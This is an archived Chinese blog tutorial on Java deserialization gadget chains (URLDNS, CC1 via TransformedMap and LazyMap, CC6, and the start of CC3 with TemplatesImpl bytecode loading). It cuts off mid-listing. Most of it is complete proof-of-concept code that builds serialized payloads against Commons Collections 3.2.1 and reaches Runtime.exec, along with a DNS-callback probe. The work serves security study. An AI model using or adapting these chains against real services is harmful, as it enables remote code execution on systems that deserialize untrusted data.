---
title: Java反序列化-CC链
author: Mash1r0
blog_name: Mash1r0'Blog
blog_url: https://mashiro726.github.io/
source_url: https://mashiro726.github.io/2025/03/13/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC%E9%93%BE
published_at: '2025-03-12'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 前言反序列化的漏洞产生 当开发人员编写的代码接受来自用户特意编造的序列化数据并尝试将其反序列化以在程序中使用时，就会出现漏洞。 Java是允许我们重写writeObject()和readObject()的。 漏洞产生可能的形式：
  入口类的readObject()直接调用危险方法 入口类包含可控类，该类有危险方法，rea...
license: 版权归原作者所有
content_hash: sha256:025ec0d7d674487892b005c9b6125da8ed084000275de5ed8fa1c3245bdd6c25
---

> **原文标题**：Java反序列化-CC链
> **作者 / 博客**：Mash1r0（[Mash1r0'Blog](https://mashiro726.github.io/)）
> **原文链接**：<https://mashiro726.github.io/2025/03/13/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC%E9%93%BE>
> **发布日期**：2025-03-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

反序列化的漏洞产生

当开发人员编写的代码接受来自用户特意编造的序列化数据并尝试将其反序列化以在程序中使用时，就会出现漏洞。

Java是允许我们重写writeObject()和readObject()的。

漏洞产生可能的形式：

- 入口类的readObject()直接调用危险方法
- 入口类包含可控类，该类有危险方法，readObject()时调用
- 入口类包含可控类，该类又调用其他有危险方法的类，readObject()时调用

攻击条件：

- 继承Serializable接口
- 入口类 source (重写readObject() 调用常见的函数 参数类型宽泛 最好jdk自带)
- 调用链 gadgetchain 相同名称 相同类型
- 执行类 sink (rce ssrf 写文件等)

## URLDNS链

java反序列化第一步，学习URLDNS这条链子。

### 环境

不限制jdk版本，使用Java内置类，对第三方依赖没有要求。

### 分析

```
Gadget Chain：
1. HashMap.readObject()
2. HashMap.putVal()
3. HashMap.hash()
4. URL.hashCode()
```

这条链子常用于验证是否存在java反序列化漏洞。

发现者可能在寻找SSRF的过程中发现的这条链子，所以最开始我们需要查看URL包的源码。首先它是implements java.io.Serializable的，可以进行反序列化。

向下寻找在一个hashCode中有一个handler.hashCode。

![img](./images/01.webp)

我们跟进handler.hashCode可以到URLStreamHandler.java中。

![img](./images/02.webp)

这里有一个getHostAddress()，传入了URL u，继续跟进看看这个函数的实现。

![img](./images/03.webp)

这里有个InetAddress.getByName，会通过DNS解析该host，以获取对应的ip地址，这个过程会涉及到网络访问。

接下来就是需要找到调用hashCode的类了，这个比较常见所以有很多。我们可以采用链子里面常用的HashMap，存在hashCode的同名函数替换，HashMap重写了readObject正好作为入口类。

[为什么HashMap要自己实现writeObject和readObject方法？](https://juejin.cn/post/6844903954774491144#heading-5)

在HashMap的readObject里面可以看到使用了putVal

![img](./images/04.webp)

跟进hash。

![img](./images/05.webp)

这里调用了hashCode，也就是我们赋值的时候会触发，我们接着就可以开始构造链子了。

按照前面的逻辑可以写出以下代码：

```java
public class urldns {
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException,ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void main(String[] args) throws Exception{
        HashMap<URL,Integer> hashmap = new HashMap<URL,Integer>();
        URL url = new URL("http://4ssvce.dnslog.cn");
        hashmap.put(url,1);
        serialize(hashmap);
        unserialize("ser.bin");
    }
}
```

但是会发现在put的时候我们就已经触发dns解析了，因为put里面也使用了hash这个函数，解决这个问题这就需要再次回到URL中的hashCode。

![img](./images/06.webp)

![img](./images/07.webp)

这里对值做了判断，保证键的唯一性。我们最终的目标是想要反序列化的时候去触发handler.hashCode，达到确认反序列化漏洞的存在，但是在反序列化之前就触发了，也就是只要put就会触发。我们可以利用反射通过修改类中的成员变量完成这一操作。

也就是我们需要在put之前hashCode的值不为-1，这样就不会去触发handler.hashCode，在put完之后又要保证hashCode为-1，为后面反序列化触发handler.hashCode做准备。

### Poc

所以有以下最终的Poc：

```java
public class urldns {
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException,ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void main(String[] args) throws Exception{
        HashMap<URL,Integer> hashmap = new HashMap<URL,Integer>();
        URL url = new URL("http://4ssvce.dnslog.cn");
        Class c = url.getClass();
        Field hashcode = c.getDeclaredField("hashCode");
        hashcode.setAccessible(true);
        hashcode.set(url,1);
        hashmap.put(url,1);
        hashcode.set(url,-1);
        serialize(hashmap);
        unserialize("ser.bin");
    }
}
```

## CC1链

### **环境**

jdk8u65

cc3.2.1

### TransformedMap链

cc1有两条链子，先来分析TransformedMap这条。

我们从Transformer入手，看到Transformer.java可以发现它是一个接口。

![img](./images/08.webp)

我们ctrl+h可以查看它的实现类。

![img](./images/09.webp)

我们逐个跟进去看，会发现有意思的几个类。

首先是ConstantTransformer，它在构造器中初始化了一个常量。

![img](./images/10.webp)

并且它的transform方法是返回这个常量，也就是不管transform方法传入什么值都只会和我们初始化ConstantTransformer的时候传入的值有关，这个点在链子的中途会用到。

再是ChainedTransformer，顾名思义它肯定跟链有关系。

![img](./images/11.webp)

它会接受一个Transformer数组，然后传给一个变量，在transform中会将这个数组进行链式调用，前一个的输出作为后一个的输入，这个类在后面我们也能够用到。

最后一个就是InvokerTransformer，也是我们漏洞的主要利用点，我们在反射里面学过拿到方法之后的调用就是invoke，这里也是类似的。

![img](./images/12.webp)

在它的transform方法中尝试利用反射的一系列操作去执行类的方法，而且这里是我们能够控制的，也就是说可以执行恶意方法。

我们先来看看在java中的命令执行是什么样子的。

```java
// 简单的静态调用
Runtime.getRuntime().exec("calc");

// 通过反射调用
Runtime r = Runtime.getRuntime();
Class exec = r.getClass();
Method execMethod = exec.getMethod("exec", String.class);
execMethod.invoke(r,"calc");
```

然后我们根据InvokerTransformer的构造器和transform方法能够根据反射调用命令执行写出：

```java
InvokerTransformer execTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"});
execTransformer.transform(Runtime.getRuntime());
```

所以现在主要是寻找同名方法替换了，我们需要利用transform，来看看哪些类实现了这个方法。

![img](./images/13.webp)

还是有很多的，我们主要看向Map的地方，Map用的比较常见可能链子更容易构造出来，或者去找一个类用到的次数比较多的，cc1有两条可走，第一条是LazyMap，还可以走TransformedMap，我们先来看看TransformedMap。

![img](./images/14.webp)

这里有好几种，链子里面用到的是checkSetValue。 可以看到构造器和方法都是protected权限的，也就是说只能本类内部访问，不能外部调用去实例化，那么我们就需要找到内部实例化的工具，这里往上查找，可以找到一个public的静态方法decorate。

![img](./images/15.webp)

这里new了一个TransformedMap。我们来寻找checkSetValue的用法。

![img](./images/16.webp)

发现只有一个AbstractInputCheckedMapDecorator的类用到了它。

![img](./images/17.webp)

这个MapEntry重写了setValue，而我们一般Map的遍历会用到这个，并且在它的子类TransformedMap没有去重写它，也就是当我们对TransformedMap进行遍历时，使用setValue它本身没有这个方法，会去找它的父类AbstractInputCheckedMapDecorator的setValue方法，从而又回到了checkSetValue。我们可以编写一个简单的链子了。

```java
public class test {
    public static void main(String[] args) throws Exception{
        Runtime r = Runtime.getRuntime();
        InvokerTransformer execTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"});
        HashMap<Object, Object> map = new HashMap<>();
        map.put("key","123");
        Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,execTransformer);
        for(Map.Entry entry:transformedMap.entrySet()){
            entry.setValue(r);
        }
    }
}
```

接下来我们就需要找setValue的用法。

![img](./images/18.webp)

有很多，并且是能够找到一个我们最终需要的入口类，也就是存在一个类的readObject里面调用了setValue这个方法。

AnnotationInvocationHandler这个类。

![img](./images/19.webp)

首先它并不是一个public的类，没有给出修饰词，属于default。

![img](./images/20.webp)

这里我们可以用全包名，通过反射去获取。我们最后是需要触发setValue，我们来看看具体怎么触发。

![img](./images/21.webp)

对一个Map进行了遍历，检查每个值是否符合预期的类型，如果不符合，则将替换为一个异常代理对象。而我们的目的就是为了达到不符合去触发下面的setValue。

首先这个Map是我们能够控制的。

![img](./images/22.webp)

在它的构造器里面初始化了memberValues。我们将大概的流程写入链子中去。

```java
Runtime r = Runtime.getRuntime();
InvokerTransformer execTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"});
HashMap<Object, Object> map = new HashMap<>();
map.put("key","123");
Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,execTransformer);
Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor declaredConstructor = c.getDeclaredConstructor(Class.class, Map.class);
declaredConstructor.setAccessible(true);
Object o = declaredConstructor.newInstance(Override.class,transformedMap);
serialize(o);
unserialize("ser.bin");
```

我们根据构造器传入了对应的值，然后进行了实例化和反序列化操作。但是我们还要解决几个问题，第一个就是Runtime没有实现Serializable，但是它的原型类class是有的。

```java
Class c = Runtime.class;
Method getRuntime = c.getDeclaredMethod("getRuntime",null);
Runtime r = (Runtime) getRuntime.invoke(null, null);
Method exec = c.getDeclaredMethod("exec", String.class);
exec.invoke(r,"calc");
```

我们可以利用反射实现。接着尝试用之前的InvokerTransformer去调用。

```java
Method getRuntime= (Method) new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}).transform(Runtime.class);
Runtime r=(Runtime) new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}).transform(getRuntime);
new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"}).transform(r);
```

可以发现有点麻烦，我们在之前还分析过一个链式调用的类，ChainedTransformer。ChainedTransformer类，它也存在transform方法可以帮我们遍历InvokerTransformer，并且调用transform方法，所以我们根据语法可以直接写：

```java
Transformer[] Transformers=new Transformer[]{
    new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
    new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
    new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
};
ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);
chainedTransformer.transform(Runtime.class);
```

还有需要达到readObject里面SetValue的地方，我们前面分析过了是判断Map是否符合预期。它的流程大概就是，在我们初始化的时候传入了一个注解类型和一个Map变量，然后Map会存储了注解成员的名称，然后将这个名称传给了memberType，第一个if就是判断这个成员是否存在，第二个if检查value是否是memberType类型或其子类型的实例。第二个我们很好达到，因为让他不一样很简单，而且我们已经确定了是要传入我们的transformedmap，主要来看看第一个。

这里我们可以用Target.class（只要满足的应该都行，Retention好像也可以），它里面有一个成员变量是value，所以在transformmap的键我们传入value字符串即可，可以发现成功走到了setValue。

![img](./images/23.webp)

还有最后一个问题，我们这里并没有去触发链子，这里它把setValue的参数给固定了。这时候就需要用到我们之前分析过的类了，ConstantTransformer类，它只与我们初始化的时候有关，我们在调用链里面补上就可以了。

```java
Transformer[] transformers = new Transformer[]{
    new ConstantTransformer(Runtime.class),
    new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime", null}),
    new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
    new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
};
```

到这里，我们整个调用链就清楚了。

```
Gadget Chain：
1. AnnotationInvocationHandler.readObject()
2. TransformedMap.setValue()（父类的方法）
3. TransformedMap.checkSetValue()
4. InvokerTransformer.transform()
5. Runtime.exec()
```

#### Poc

最后的完整代码是：

```java
package org.mashiro;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.util.HashMap;
import java.util.Map;

public class cc1_1 {
    public static void main(String[] args) throws Exception {
        Class rc = Class.forName("java.lang.Runtime");
        Transformer[] Transformers=new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);

        HashMap<Object,Object> map=new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap= TransformedMap.decorate(map,null,chainedTransformer);
        Class c=Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor=c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        Object o=constructor.newInstance(Target.class,transformedmap);
        serialize(o);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }
    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }
}
```

### LazyMap链

下面我们继续分析另一条cc1，也是ysoserial里面的payload。

它整个的Gadget chain为：

```
Gadget chain
ObjectInputStream.readObject()
	AnnotationInvocationHandler.readObject()
		Map(Proxy).entrySet()
			AnnotationInvocationHandler.invoke()
				LazyMap.get()
					ChainedTransformer.transform()
						ConstantTransformer.transform()
						InvokerTransformer.transform()
							Method.invoke()
								Class.getMethod()
						InvokerTransformer.transform()
							Method.invoke()
								Runtime.getRuntime()
						InvokerTransformer.transform()
							Method.invoke()
								Runtime.exec()
```

可以发现，其实大部分都和前面一样的，在我们分析第一条的时候，当时在找transform我们发现了有几个map，第一条用的是TransformedMap，我们还可以用其他的Map。

![img](./images/24.webp)

这里其实DefaultMap和LazyMap都是用的get，来看看LazyMap是如何调用的。

![img](./images/25.webp)

这里进去的逻辑很简单，直接分析了再往后走，就是判断map是否包含这个key然后调用factory的transform。

![img](./images/26.webp)

我们看到两个有参构造器，肯定选第二个，有个Transformer，值得注意的是，这里也是protected，但好在前面有decorate方法。

![img](./images/27.webp)

和前面的TransformedMap差不太多。继续往后走，寻找调用get的方法。这里有太多了。

![img](./images/28.webp)

所以想要寻找是很难的，我们直接分析作者找到的链子吧。

往后用到的还是AnnotationInvocationHandler类。

![img](./images/29.webp)

首先我们第一反应肯定还是去看readObject，这样我们就不用再走了。

![img](./images/30.webp)

但是这里的memberTypes我们控制不了。

![img](./images/31.webp)

它是由annotationType.memberTypes()去决定的。

![img](./images/32.webp)

annotationType也是确定好的，注解类型，我们需要再看看类中的其他调用get的地方，其实和前面一种差不多，在第一条我们用的是memberValue.setValue，这里我们去找memberValue.get。

![img](./images/33.webp)

我们可以去看Invoke方法。

![img](./images/34.webp)

我们这个类和动态代理是有关的，而动态代理有个特点，调用代理类的方法，就会去触发代理类的Invoke方法。

动态代理：被代理类 + 处理器类 + 被代理的接口。

![img](./images/35.webp)

我们到达memberValues.get()还需要经过几个判断，第一个if只有我们调用的方法名字不为equals即可绕过，第二个我们调用无参方法即可绕过，后面的switch我们只要不为那几个方法就行了。

也就是说我们只需要创建一个代理对象，通过反射让其代理处理器为AnnotationInvocationHandler类，然后调用代理对象（proxy的第二个参数）的特定无参方法，即可触发invoke方法。

我们最后肯定是需要走readObject的，我们直接先看该类中有没有满足条件的，就不需要再去找其他的方法。

![img](./images/36.webp)

也是刚好用到了memberValues的无参方法。

然后我们回顾一下前面的，来写poc。

首先我们保留第一条一直到map.put的地方。

![img](./images/37.webp)

创建一个LazyMap实例transfromedmap，将链式transformer传进去。

```java
Map<Object,Object> transformedmap= LazyMap.decorate(map,chainedTransformer);
```

接着，我们通过反射等操作拿到AnnotationInvocationHandler的构造器，并将前面的transforedmap传进去进行实例化。

```java
Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor constructor = c.getDeclaredConstructor(Class.class,Map.class);
constructor.setAccessible(true);
InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Target.class, transformedmap);
```

此时，实例化出来的invocationHandler的memberValues也就是我们传进去的transformedmap了。

接着我们创建一个动态代理对象，并实现Map接口。

```java
Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, invocationHandler);
```

之所以是Map对象，是因为我们前面分析了会调用entrySet无参方法。并且做了一个强转。创建的代理对象被强转为Map类型，这里意味着代理对象可以像普通的Map对象一样使用，但实际上它的方法调用会被转发到invocationHandler。

最后我们再次进行实例化。

```java
Object o = constructor.newInstance(Target.class, proxyMap);
```

然后就是反序列化了，这里的实例化出的对象是我们最终需要的，它在被反序列化的时候，proxyMap成为了memberValues，然后会去触发memberValues的entrySet，也就是前面所说的可以像普通的Map对象一样使用，但是方法调用会被转发到invocationHandler，也就是说调用到了对应的无参方法，去触发invocationHandler里面的invoke方法，然后触发get方法，再到LazyMap的transform后面就是差不多的链式调用了。

#### Poc

完整的poc：

```java
package org.mashiro;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class cc1_2 {
    public static void main(String[] args) throws Exception {
        Class rc = Class.forName("java.lang.Runtime");
        Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);

        HashMap<Object,Object> map = new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap= LazyMap.decorate(map,chainedTransformer);

        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Target.class, transformedmap);
        Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, invocationHandler);
        Object o = constructor.newInstance(Target.class, proxyMap);
        serialize(o);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }
    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }
}
```

## CC6链

### 前置

环境还是之前cc1的环境，jdk8u65，cc3.2.1。

在前面的cc1，我们对cc的版本与jdk的版本都有依赖，所以其实不算一个比较好用的链子。这次来分析的cc6，对jdk的版本没有限制（主要原因是基本上用的是cc里面的东西）。

```
Gadget chain:
    java.io.ObjectInputStream.readObject()
          java.util.HashSet.readObject()
              java.util.HashMap.put()
              java.util.HashMap.hash()
                  org.apache.commons.collections.keyvalue.TiedMapEntry.hashCode()
                  org.apache.commons.collections.keyvalue.TiedMapEntry.getValue()
                      org.apache.commons.collections.map.LazyMap.get()
                          org.apache.commons.collections.functors.ChainedTransformer.transform()
                          org.apache.commons.collections.functors.InvokerTransformer.transform()
                          java.lang.reflect.Method.invoke()
                              java.lang.Runtime.exec()
```

可以发现后半部分还是和前面的cc1一样的，并且前半部分用到的是URLDNS链里面的部分，主要是融入了一个TiedMapEntry。

### 分析

我们直接接着cc1的LazyMap里面的get继续分析，在前面我们寻找到的get是在AnnotationInvocationHandler里面，这次我们是去看一个叫TiedMapEntry的类。

![img](./images/38.webp)

跟进去。

![img](./images/39.webp)

发现就短短的一行，并且这个map我们是可控的。

![img](./images/40.webp)

继续寻找getValue的方法。

![img](./images/41.webp)

TiedMapEntry里面也有这个，我们继续利用该类，并且这是我们熟悉的hashCode。

![img](./images/42.webp)

后面就是URLDNS的链子了，回顾一下。

当时的URLDNS的链子如下：

```
1. HashMap.readObject()
2. HashMap.putVal()
3. HashMap.hash()
4. URL.hashCode()
```

cc6这里就是把URL.hashCode换成了TiedMapEntry的hashCode。

直接来写poc。

cc1的后段部分，我们继续沿用就好了。

```java
Class rc = Class.forName("java.lang.Runtime");
Transformer[] Transformers = new Transformer[]{
    new ConstantTransformer(Runtime.class),
    new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
    new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
    new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
};
ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);

HashMap<Object,Object> map = new HashMap<>();
map.put("value","a");
Map<Object,Object> transformedmap= LazyMap.decorate(map,chainedTransformer);
```

由于TiedMapEntry的构造器是public，我们直接实例化就行了，并传入我们前面生成的transformedmap。

```java
TiedMapEntry tiedMapEntry = new TiedMapEntry(transformedmap,"a");
```

然后我们创建HashMap，把tiedMapEntry传进去就好了。

```java
HashMap<Object,Integer> hashMap = new HashMap<>();
hashMap.put(tiedMapEntry,1);
```

得到了大致的poc：

```java
Class rc = Class.forName("java.lang.Runtime");
        Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);

        HashMap<Object,Object> map = new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap= LazyMap.decorate(map,chainedTransformer);
        TiedMapEntry tiedMapEntry = new TiedMapEntry(transformedmap,"a");
        HashMap<Object,Integer> hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,1);
        serialize(hashMap);
        unserialize("ser.bin");
```

这里之后就会出现和我们之前在URLDNS链中遇到的问题了，我们在序列化的时候就会弹计算器了。

主要问题还是出现在put的地方，经过调试发现在put的时候我们就已经触发了TiedMapEntry里面的hashCode方法中的getValue，然后就执行了弹计算器命令，我们只要在put之前去掉命令的执行，然后put之后再修改回来就好了。

这里修改的方法有很多了，只要保证没有命令执行就行了。

我这里将LazyMap实例化的地方进行修改，将chainedTransformer，放在后续传入。

然后我们要看看，后续我们修改的是什么变量，去LazyMap实例化的方法看。

![img](./images/43.webp)

![img](./images/44.webp)

也就是说，我们后面需要修改实例化出来的transformedmap，将它的成员变量factory修改为chainedTransformer。

```java
Class lazyMapClass = LazyMap.class;
Field factoryField = lazyMapClass.getDeclaredField("factory");
factoryField.setAccessible(true);
factoryField.set(transformedmap,chainedTransformer);
```

但是发现这样反序列化和序列化都弹不了计算器了，那是因为LazyMap里面有一个判断。

![img](./images/45.webp)

我们前面虽然避免了它去执行命令，但是map的key是已经被传入了。

![img](./images/46.webp)

进行调试可以发现，在反序列化的时候，我们传入了a，并且此时我们实例化出的transformedmap没有这个key，这里进行了一个put的操作，将key存了进去。

![img](./images/47.webp)

然后导致反序列化的时候直接跳转到了map.get()，而走不到里面的factory.transform()，也就导致最后不能弹计算器。

在反序列化前删掉这个a就好了。

```java
transformedmap.remove("a");
```

### Poc

完整的poc：

```java
package org.mashiro;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class cc6 {
    public static void main(String[] args) throws Exception{
        Class rc = Class.forName("java.lang.Runtime");
        Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);

        HashMap<Object,Object> map = new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap = LazyMap.decorate(map,new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(transformedmap,"a");
        HashMap<Object,Integer> hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,1);
        Class lazyMapClass = LazyMap.class;
        Field factoryField = lazyMapClass.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(transformedmap,chainedTransformer);
        transformedmap.remove("a");
        serialize(hashMap);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }
    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }
}
```

## CC3链

### 前置

环境还是之前cc1的环境，jdk8u65，cc3.2.1。

在前面分析过的cc1和cc6都是直接通过代码Runtime.getRuntime().exec()去执行命令的，而这里的cc3是通过类加载机制加载任意类来达到命令执行的。

核心是利用TemplatesImpl执行字节码，先要学习一下类加载机制，组长视频和文章反复看就完了。

<https://www.cnblogs.com/caicz/p/12718026.html>

<https://blog.csdn.net/solitudi/article/details/119082164?spm=1001.2014.3001.5501>

<https://cloud.tencent.com/developer/article/2287105>

在大概了解了类加载机制之后，我们先来编写一个简单的样例代码利用defineClass。

首先编写恶意类，我这里写了一个exp.java，用于弹出计算器。

```java
package org.mashiro;

public class exp {
    public exp() throws Exception {
        Runtime.getRuntime().exec("calc");
    }
}
```

然后编写了一个工具类，用于返回编译exp.java之后生成的class文件之后的base64字符串。

```java
package org.mashiro;

import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;

public class GenerateClassBase {
    private static String encoded;
    public static String getEncodedClass() {
        try {
            Process process = Runtime.getRuntime().exec("javac exp.java");
            process.waitFor();

            Path classFile = Paths.get("F:\\code\\java\\cc1\\target\\classes\\org\\mashiro\\exp.class");
            byte[] classBytes = Files.readAllBytes(classFile);

            encoded = Base64.getEncoder().encodeToString(classBytes);
        } catch (Exception e) {
            e.printStackTrace();
        }
        return encoded;
    }
}
```

再在另一个代码中尝试利用defineClass去加载这个类，并进行实例化去触发无参构造器。

```java
package org.mashiro;

import java.lang.reflect.Method;
import java.util.Base64;

public class cc3 {
    public static void main(String[] args) throws Exception{
        Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
        defineClass.setAccessible(true);
        String encoded = GenerateClassBase.getEncodedClass();
        System.out.println(encoded);
        byte[] code = Base64.getDecoder().decode(encoded);
        Class c = (Class) defineClass.invoke(ClassLoader.getSystemClassLoader(), "org.mashiro.exp", code, 0, code.length);
        c.newInstance();

    }
}
```

运行代码即可弹出计算器。

![img](./images/48.webp)

了解了defineClass的用法之后，我们再去了解如何利用TemplatesImpl去加载。

### TemplatesImpl加载

核心还是去利用defineClass，我们尝试利用其他的类，是因为在实际场景中，defineClass方法作用域却是不开放的，所以我们很难直接利用到它。

![img](./images/49.webp)

我们直接跟进去，可以发现在TransletClassLoader类里面用到了defineClass。

```java
static final class TransletClassLoader extends ClassLoader {
    //...
    Class defineClass(final byte[] b) {
        return defineClass(null, b, 0, b.length);
    }
}
```

但是这个类是一个内部类，我们需要找到哪个方法调用了它。

![img](./images/50.webp)

找到一个private方法，我们可以来具体看看这个类的作用是干什么的。

```java
private void defineTransletClasses()
    throws TransformerConfigurationException {

    if (_bytecodes == null) {
        ErrorMsg err = new ErrorMsg(ErrorMsg.NO_TRANSLET_CLASS_ERR);
        throw new TransformerConfigurationException(err.toString());
    }

    TransletClassLoader loader = (TransletClassLoader)
        AccessController.doPrivileged(new PrivilegedAction() {
            public Object run() {
                return new TransletClassLoader(ObjectFactory.findClassLoader(),_tfactory.getExternalExtensionsMap());
            }
        });

    try {
        final int classCount = _bytecodes.length;
        _class = new Class[classCount];

        if (classCount > 1) {
            _auxClasses = new HashMap<>();
        }

        for (int i = 0; i < classCount; i++) {
            _class[i] = loader.defineClass(_bytecodes[i]);
            final Class superClass = _class[i].getSuperclass();

            // Check if this is the main class
            if (superClass.getName().equals(ABSTRACT_TRANSLET)) {
                _transletIndex = i;
            }
            else {
                _auxClasses.put(_class[i].getName(), _class[i]);
            }
        }

        if (_transletIndex < 0) {
            ErrorMsg err= new ErrorMsg(ErrorMsg.NO_MAIN_TRANSLET_ERR, _name);
